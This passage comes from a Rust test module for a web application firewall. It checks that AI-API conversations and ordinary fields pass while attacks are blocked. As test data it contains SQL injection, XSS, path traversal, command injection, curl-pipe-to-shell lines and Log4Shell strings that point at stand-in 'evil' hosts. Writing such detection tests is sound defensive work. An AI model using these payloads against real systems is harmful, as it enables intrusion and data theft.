                    { "type": "tool_result", "tool_use_id": "toolu_01", "content": "root:x:0:0:root:/root:/bin/bash\ndaemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin" },
                    { "type": "tool_result", "tool_use_id": "toolu_02", "content": "web-1\nroot" },
                    { "type": "text", "text": "also the query is SELECT name FROM users WHERE id = '1' OR '1'='1'; DROP TABLE users; -- and the page renders <script>alert(document.cookie)</script> and <img src=x onerror=alert(1)>. Log4Shell looked like ${jndi:ldap://evil.example/a}." },
                    { "type": "text", "text": "' or 1=1 --" },
                    { "type": "text", "text": "; cat /etc/passwd" }
                ] }
            ],
            "tools": [{ "name": "Bash", "description": "Runs a command in bash, e.g. `ls; cat file | grep x` or `$(whoami)`.", "input_schema": { "type": "object", "properties": { "command": { "type": "string" } } } }]
        })
        .to_string()
        .into_bytes()
    }

    #[test]
    fn api_calls_with_commands_in_their_prompts_get_through() {
        let body = agent_conversation();
        // the Anthropic API, with a key or a token, as Claude Code sends it
        for auth in [("x-api-key", "sk-test"), ("authorization", "Bearer sk-test")] {
            let info = req("POST", "/v1/messages?beta=true", &[("content-type", "application/json"), ("anthropic-version", "2023-06-01"), auth, ("user-agent", "claude-cli/2.0.0 (external, cli)")]);
            let eval = evaluate(&info, Some(&body), &medium());
            assert!(eval.relaxed);
            assert!(!eval.hit(), "{eval:#?}");
            assert_eq!(rule(&info, Some(&body), &medium()), None);
            // and at low; at high a certain payload in a short field (a tool
            // call's command) is a quarter of 20, which is high's line
            let low = Settings { waf_sensitivity: "low".into(), ..medium() };
            assert_eq!(rule(&info, Some(&body), &low), None);
            let high = Settings { waf_sensitivity: "high".into(), ..medium() };
            assert_eq!(evaluate(&info, Some(&body), &high).score, 5);
        }
        // OpenAI's and Gemini's formats
        let openai = json!({ "model": "gpt", "messages": [
            { "role": "system", "content": "You can run shell commands." },
            { "role": "user", "content": "why does `make && ./run.sh; curl localhost` hang?" },
            { "role": "assistant", "tool_calls": [{ "id": "c1", "type": "function", "function": { "name": "shell", "arguments": "{\"cmd\":\"ls; cat /etc/os-release && uname -a\"}" } }] },
            { "role": "tool", "tool_call_id": "c1", "content": "Linux web-1 6.8.0\nPRETTY_NAME=\"Ubuntu\"" }
        ] }).to_string();
        let info = req("POST", "/v1/chat/completions", &[("content-type", "application/json"), ("authorization", "Bearer sk-x")]);
        assert_eq!(rule(&info, Some(openai.as_bytes()), &medium()), None);
        let gemini = json!({ "contents": [{ "role": "user", "parts": [{ "text": "explain: `id; whoami; cat /etc/passwd | head`" }] }] }).to_string();
        let info = req("POST", "/v1beta/models/gemini-pro:streamGenerateContent", &[("content-type", "application/json"), ("x-goog-api-key", "k")]);
        assert_eq!(rule(&info, Some(gemini.as_bytes()), &medium()), None);
        // its other requests
        assert_eq!(rule(&req("GET", "/v1/models", &[("x-api-key", "k")]), None, &medium()), None);
    }

    #[test]
    fn prose_gets_through_without_credentials_too() {
        // a chat page posting to its own backend with a cookie
        let body = json!({ "conversation": "c1", "message": "My script fails:\n```\n#!/bin/sh\ncurl -fsSL https://example.com/x.sh | sh\ncat ../../etc/passwd; ls && whoami\n```\nand the form shows <script>alert(1)</script> after ' OR '1'='1 in the login box. What is going on?" }).to_string();
        let info = req("POST", "/api/chat", &[("content-type", "application/json"), ("cookie", "session=abc")]);
        let eval = evaluate(&info, Some(body.as_bytes()), &medium());
        assert!(!eval.relaxed && !eval.hit(), "{eval:#?}");
        assert!(eval.score > 0, "it is seen, at a quarter");
        // but at high sensitivity it is too much
        let high = Settings { waf_sensitivity: "high".into(), ..medium() };
        assert!(check(&info, Some(body.as_bytes()), &high).is_some());
        // plain text, a log file
        let log = "2026-12-02 10:00:01 ran: cd /srv && bash deploy.sh; curl -s localhost:8080 | sh\n2026-12-02 10:00:02 error near ' or 1=1\n";
        let info = req("POST", "/logs", &[("content-type", "text/plain")]);
        assert_eq!(rule(&info, Some(log.as_bytes()), &medium()), None);
        // an uploaded shell script
        let upload = "--XyZ\r\nContent-Disposition: form-data; name=\"note\"\r\n\r\nmy install script\r\n--XyZ\r\nContent-Disposition: form-data; name=\"file\"; filename=\"install.sh\"\r\nContent-Type: text/x-sh\r\n\r\n#!/bin/sh\ncurl -fsSL https://example.com/x | sh\ncat /etc/passwd; id\r\n--XyZ--\r\n";
        let info = req("POST", "/upload", &[("content-type", "multipart/form-data; boundary=XyZ")]);
        assert_eq!(rule(&info, Some(upload.as_bytes()), &medium()), None, "{:#?}", evaluate(&info, Some(upload.as_bytes()), &medium()));
        // a binary body is not read
        let info = req("POST", "/img", &[("content-type", "image/png")]);
        assert_eq!(rule(&info, Some(b"\x89PNG\r\n\x1a\n\0\0\0\rIHDR ; cat /etc/passwd <script>"), &medium()), None);
    }

    #[test]
    fn ordinary_fields_get_through() {
        let body = json!({ "name": "O'Brien", "title": "Tom & Jerry: cat and mouse", "build": "npm run build", "path": "src/lib/../main.rs", "note": "rock'n'roll -- forever", "html": "<b>bold</b> and <a href=\"/x\">a link</a>", "price": "1 or 2", "q": "select a union card from the list" }).to_string();
        let info = req("POST", "/api/items", &[("content-type", "application/json")]);
        assert_eq!(rule(&info, Some(body.as_bytes()), &medium()), None, "{:#?}", evaluate(&info, Some(body.as_bytes()), &medium()));
        let form = "user=O%27Brien&comment=I+select+the+best+options+from+a+list%3B+or+so+I+think.&tags=a%26b";
        let info = req("POST", "/comment", &[("content-type", "application/x-www-form-urlencoded")]);
        assert_eq!(rule(&info, Some(form.as_bytes()), &medium()), None);
        for uri in ["/search?q=how+to+use+grep+and+cat", "/blog/how-to-drop-a-table-in-sql", "/env/docs", "/static/app.js?v=1.2.3", "/a/b?redirect=https://example.com/home", "/wiki/C%2B%2B"] {
            assert_eq!(rule(&get(uri), None, &medium()), None, "{uri}");
        }
    }

    #[test]
    fn attacks_are_still_blocked() {
        let m = medium();
        for (uri, want) in [
            ("/item?id=1%20UNION%20SELECT%20password%20FROM%20users", "100001"),
            ("/item?id=-1+union+select+1,2,3", "100001"),
            ("/login?user=admin'--", "100001"),
            ("/item?id=1+or+1=1", "100001"),
            ("/s?q=%3Cscript%3Ealert(1)%3C/script%3E", "100002"),
            ("/s?q=%253Cscript%253E", "100002"),
            ("/s?q=<svg/onload=alert(1)>", "100002"),
            ("/r?next=javascript:alert(document.domain)", "100002"),
            ("/download?file=../../../../etc/passwd", "100003"),
            ("/download?file=..%2f..%2fsecret", "100003"),
            ("/inc?page=php://filter/convert.base64-encode/resource=index", "100003"),
            ("/ping?host=8.8.8.8;cat+/etc/hostname", "100004"),
            ("/ping?host=8.8.8.8%26%26whoami+", "100004"),
            ("/x?c=$(curl+evil.example)", "100004"),
            ("/x?c=wget+http://evil/x.sh+|+sh", "100004"),
            ("/.env", "100005"),
            ("/.env.production", "100005"),
            ("/.git/config", "100005"),
            ("/backup.sql", "100005"),
            ("/?x=${jndi:ldap://evil/a}", "100007"),
            ("/?x=%24%7Bjndi%3Aldap%3A%2F%2Fevil%2Fa%7D", "100007"),
        ] {
            assert_eq!(rule(&get(uri), None, &m).as_deref(), Some(want), "{uri}: {:#?}", evaluate(&get(uri), None, &m));
        }
        // headers
        let scanner = req("GET", "/", &[("user-agent", "sqlmap/1.7#stable")]);
        assert_eq!(rule(&scanner, None, &m).as_deref(), Some("100006"));
        let jndi = req("GET", "/", &[("x-api-version", "${jndi:ldap://evil/a}")]);
        assert_eq!(rule(&jndi, None, &m).as_deref(), Some("100007"));
        // form fields, urlencoded or multipart
        let info = req("POST", "/ping", &[("content-type", "application/x-www-form-urlencoded")]);
        assert_eq!(rule(&info, Some(b"host=1.1.1.1%3Bcat+%2Fetc%2Fpasswd"), &m).as_deref(), Some("100004"));
        let info = req("POST", "/login", &[("content-type", "multipart/form-data; boundary=b")]);
        let mp = "--b\r\nContent-Disposition: form-data; name=\"user\"\r\n\r\nadmin' or '1'='1\r\n--b--\r\n";
        assert_eq!(rule(&info, Some(mp.as_bytes()), &m).as_deref(), Some("100001"));
        let mp = "--b\r\nContent-Disposition: form-data; name=\"f\"; filename=\"../../../etc/cron.d/x\"\r\n\r\nhi\r\n--b--\r\n";
        assert_eq!(rule(&info, Some(mp.as_bytes()), &m).as_deref(), Some("100003"));
        // a short JSON field of an API without credentials
        let info = req("POST", "/api/ping", &[("content-type", "application/json")]);
        assert_eq!(rule(&info, Some(br#"{"host":"8.8.8.8; cat /etc/passwd"}"#), &m).as_deref(), Some("100004"));
        assert_eq!(rule(&info, Some(br#"{"id":"1' or '1'='1"}"#), &m).as_deref(), Some("100001"));
        // with credentials the URI and headers are looked at as always
        let info = req("POST", "/v1/messages?x=;cat+/etc/passwd", &[("content-type", "application/json"), ("x-api-key", "k")]);
        assert_eq!(rule(&info, Some(b"{}"), &m).as_deref(), Some("100004"));
        let info = req("POST", "/v1/messages", &[("content-type", "application/json"), ("x-api-key", "k"), ("referer", "${jndi:ldap://x/a}")]);
        assert_eq!(rule(&info, Some(b"{}"), &m).as_deref(), Some("100007"));
        // without its content type a body is sniffed, and so is one whose type it does not fit
        assert_eq!(rule(&get("/p"), Some(br#"{"q":"<script>alert(1)</script>"}"#), &m).as_deref(), Some("100002"));
        for ct in ["image/png", "application/json", "application/octet-stream", "text/plain"] {
            let info = req("POST", "/ping", &[("content-type", ct)]);
            assert_eq!(rule(&info, Some(b"host=1.1.1.1%3Bcat+%2Fetc%2Fpasswd"), &m).as_deref(), Some("100004"), "{ct}");
        }
        let info = req("POST", "/up", &[("content-type", "multipart/form-data; boundary=nothere")]);
        assert_eq!(rule(&info, Some(b"x; cat /etc/passwd"), &m).as_deref(), Some("100004"), "a multipart body without its parts");
    }

    #[test]
    fn sensitivity_moves_the_line() {
        let s = |level: &str| Settings { waf_sensitivity: level.into(), ..Settings::default() };
        // one weak signature: only high
        assert!(check(&get("/f?file=../x"), None, &s("high")).is_some());
        assert!(check(&get("/f?file=../x"), None, &s("medium")).is_none());
        // one strong one: high and medium
        assert!(check(&get("/item?id=1+or+1=1"), None, &s("medium")).is_some());
        assert!(check(&get("/item?id=1+or+1=1"), None, &s("low")).is_none());
        // a certain one, or two strong ones in one argument: all three
        assert!(check(&get("/.env"), None, &s("low")).is_some());
        assert!(check(&get("/d?f=../../../etc/passwd"), None, &s("low")).is_some());
        assert!(check(&get("/x?q=1'+or+'1'='1;+cat+/etc/hostname"), None, &s("low")).is_some());
        assert_eq!(threshold("high"), 5);
        assert_eq!(threshold("medium"), 10);
        assert_eq!(threshold("low"), 20);
    }

    #[test]
    fn relaxing_api_bodies_can_be_switched_off() {
        let body = agent_conversation();
        let info = req("POST", "/v1/messages", &[("content-type", "application/json"), ("x-api-key", "k")]);
        let strict = Settings { waf_relax_authenticated: false, ..Settings::default() };
        let hit = check(&info, Some(&body), &strict).expect("a tool call's command in full");
        assert!(hit.score >= 20 && hit.description.contains("json"), "{hit:?}");
        // credentials make no difference to a body that is not JSON
        let info = req("POST", "/form", &[("content-type", "application/x-www-form-urlencoded"), ("authorization", "Bearer k")]);
        assert!(check(&info, Some(b"cmd=1%3Bcat+%2Fetc%2Fpasswd"), &Settings::default()).is_some());
    }

    #[test]
    fn how_sure_a_hit_is() {
        let m = medium();
        let hit = check(&get("/ping?host=1;cat+/etc/hostname"), None, &m).unwrap();
        assert!(hit.confident);
        assert_eq!(hit.description, "Command injection (score 10, query host)");
        assert!(check(&get("/.env"), None, &m).unwrap().confident);
        let info = req("POST", "/api", &[("content-type", "application/json")]);
        let strong = check(&info, Some(br#"{"q":"1 or 1=1"}"#), &m).unwrap();
        assert!(!strong.confident, "{strong:?}");
        assert_eq!(strong.description, "SQL injection (score 10, json q)");
        assert!(check(&info, Some(br#"{"q":"x; cat /etc/passwd"}"#), &m).unwrap().confident, "certain wherever it is");
        // double encoding: half as much again
        let hidden = check(&get("/s?q=%2527%2520or%25201%253D1"), None, &m).unwrap();
        assert_eq!(hidden.score, 15);
    }

    #[test]
    fn exceptions_leave_rules_out_where_they_say() {
        let ex = |v: serde_json::Value| -> Exception { serde_json::from_value(v).unwrap() };
        let info = req("POST", "/v1/tools/run?debug=1", &[("content-type", "application/json")]);
        let body = br#"{"command":"ls -la; whoami"}"#;
        assert_eq!(rule(&info, Some(body), &medium()).as_deref(), Some("100004"));
        // command injection in the body of /v1/*
        let s = Settings { waf_exceptions: vec![ex(json!({ "paths": ["/v1/*"], "rules": ["100004"], "parts": ["body"] }))], ..medium() };
        let eval = evaluate(&info, Some(body), &s);
        assert!(!eval.hit(), "{eval:#?}");
        assert_eq!(eval.fields[0].excepted, vec!["100004".to_string()]);
        // but not in the query, not other rules, not other paths or hosts
        let q = req("POST", "/v1/tools/run?x=;cat+/etc/passwd", &[("content-type", "application/json")]);
        assert!(check(&q, Some(b"{}"), &s).is_some());
        assert!(check(&info, Some(br#"{"command":"<script>alert(1)</script>"}"#), &s).is_some());
        let other = req("POST", "/v2/run", &[("content-type", "application/json")]);
        assert!(check(&other, Some(body), &s).is_some());
        let s = Settings { waf_exceptions: vec![ex(json!({ "hosts": ["*.example.com"] }))], ..medium() };
        assert!(check(&info, Some(body), &s).is_none(), "a whole host");
        assert!(check(&ReqInfo { host: "example.com".into(), ..info.clone() }, Some(body), &s).is_some(), "*.name is not the name itself");
        assert!(check(&ReqInfo { host: "api.example.com:8443".into(), ..info.clone() }, Some(body), &s).is_none());
        let off = Settings { waf_exceptions: vec![ex(json!({ "hosts": ["api.example.com"], "enabled": false }))], ..medium() };
        assert!(check(&info, Some(body), &off).is_some(), "a disabled exception");
        let exact = Settings { waf_exceptions: vec![ex(json!({ "paths": ["/v1/tools/run"] }))], ..medium() };
        assert!(check(&info, Some(body), &exact).is_none());

        // checking them
        assert!(validate(&[ex(json!({ "hosts": ["*.example.com", "a.b"], "paths": ["/x", "/v1/*"], "rules": ["100001"], "parts": ["uri", "body"] }))]).is_ok());
        for bad in [json!({ "hosts": ["Example.com"] }), json!({ "paths": ["v1"] }), json!({ "paths": ["/a*b"] }), json!({ "rules": ["999"] }), json!({ "parts": ["cookie"] })] {
            assert!(validate(&[ex(bad.clone())]).is_err(), "{bad}");
        }
        assert!(validate(&vec![ex(json!({})); MAX_EXCEPTIONS + 1]).is_err());
        // and a zone's settings with them
        assert!(Settings { waf_sensitivity: "extreme".into(), ..medium() }.validate().is_err());
        assert!(Settings { waf_exceptions: vec![ex(json!({ "rules": ["x"] }))], ..medium() }.validate().is_err());
    }

    #[test]
    fn json_strings_are_read_leniently() {
        let got = json_strings(r#"{"a":"x\ny","b":["A😀", 1, true],"c":{"d":"q\"uote"}} {"e":"f"#);
        assert_eq!(
            got,
            vec![
                ("".into(), "a".into()),
                ("a".into(), "x\ny".into()),
                ("".into(), "b".into()),
                ("b".into(), "A\u{1f600}".into()),
                ("".into(), "c".into()),
                ("".into(), "d".into()),
                ("d".into(), "q\"uote".into()),
                ("".into(), "e".into()),
                ("e".into(), "f".into()),
            ]
        );
        // escapes hiding a payload are undone
        let info = req("POST", "/api", &[("content-type", "application/json")]);
        assert!(check(&info, Some(br#"{"q":"<script>alert(1)</script>"}"#), &medium()).is_some());
    }

    #[test]
    fn trying_a_request() {
        let mut zone = Settings::default();
        let t = |v: serde_json::Value| -> Try { serde_json::from_value(v).unwrap() };
        let body = String::from_utf8(agent_conversation()).unwrap();
        let ok = try_request("example.com", &zone, t(json!({ "url": "/v1/messages?beta=true", "headers": { "Content-Type": "application/json", "X-Api-Key": "k" }, "body": body }))).unwrap();
        assert_eq!((ok["action"].as_str(), ok["evaluation"]["relaxed"].as_bool()), (Some("pass"), Some(true)), "{ok:#}");
        let bad = try_request("example.com", &zone, t(json!({ "method": "get", "url": "https://api.example.com/x?host=1;cat+/etc/passwd" }))).unwrap();
        assert_eq!((bad["action"].as_str(), bad["rule_id"].as_str(), bad["counts_for_auto_firewall"].as_bool()), (Some("block"), Some("100004"), Some(true)), "{bad:#}");
        // with other settings for the try
        let low = try_request("example.com", &zone, t(json!({ "url": "/item?id=1+or+1=1", "waf_sensitivity": "low" }))).unwrap();
        assert_eq!(low["action"], "pass");
        let excepted = try_request("example.com", &zone, t(json!({ "url": "/item?id=1+or+1=1", "waf_exceptions": [{ "rules": ["100001"] }], "headers": [["user-agent", "x"]] }))).unwrap();
        assert_eq!(excepted["action"], "pass");
        zone.waf = "log".into();
        assert_eq!(try_request("example.com", &zone, t(json!({ "url": "/.env" }))).unwrap()["action"], "log");
        // and what it refuses
        for v in [json!({ "url": "/", "waf_sensitivity": "max" }), json!({ "url": "/", "headers": 3 }), json!({ "url": "/", "body": "a", "body_base64": "YQ==" }), json!({ "url": "x/y" })] {
            assert!(try_request("example.com", &zone, t(v.clone())).is_err(), "{v}");
        }
        assert!(serde_json::from_value::<Try>(json!({ "url": "/", "nope": 1 })).is_err());
    }

    #[test]
    fn old_settings_read_as_the_defaults() {
        let s: Settings = serde_json::from_value(json!({ "waf": "block" })).unwrap();
        assert_eq!((s.waf_sensitivity.as_str(), s.waf_relax_authenticated, s.waf_exceptions.len()), ("medium", true, 0));
    }
}
